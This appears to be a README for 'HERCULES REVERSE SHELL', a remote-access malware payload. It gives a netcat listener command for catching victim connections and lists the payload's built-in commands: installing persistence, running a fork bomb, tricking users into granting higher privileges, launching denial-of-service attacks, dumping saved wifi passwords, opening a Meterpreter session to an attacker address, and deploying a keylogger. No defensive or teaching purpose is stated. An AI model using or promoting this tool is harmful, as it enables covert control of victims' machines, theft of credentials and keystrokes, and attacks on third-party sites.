HERCULES REVERSE SHELL is a customized reverse shell payload, it has few special commands for more advanced control over remote host.

#HOW TO USE

After creating the payload use this netcat command for handling the connections

`nc -l -p "Local Port Here"` 

                                                                                                     
        [ COMMAND ]                                       [DESCRIPTION]                                 
                            
                                                                                                     
        ~PERSSISTENCE                         Installs a persistence module for continious acces

        ~DISTRACT                             Executes a fork bomb bat file for distraction

        ~PLEASE                               Asks users comfirmation for higher privilidge operations

        ~DOS -A "www.targetsite.com"          Starts a denial of service atack

        ~WIFI-LIST                            Dumps all wifi history data with passwords

        ~METERPRETER --http "10.0.0.1:4444"   Creates a meterpreter connection to metasploit (http/https/tcp)

        ~KEYLOGGER-DEPLOY                     Installs a keylogger module and logs all keystrokes

        ~KEYLOGGER-DUMP                       Dumps all loged keystrokes

        ~MIGRATE "10.0.0.1:4444" 2222         Creates a reverse http meterpreter session at given pid (EXPERIMENTAL)  
                                                                                                     
                                                                                   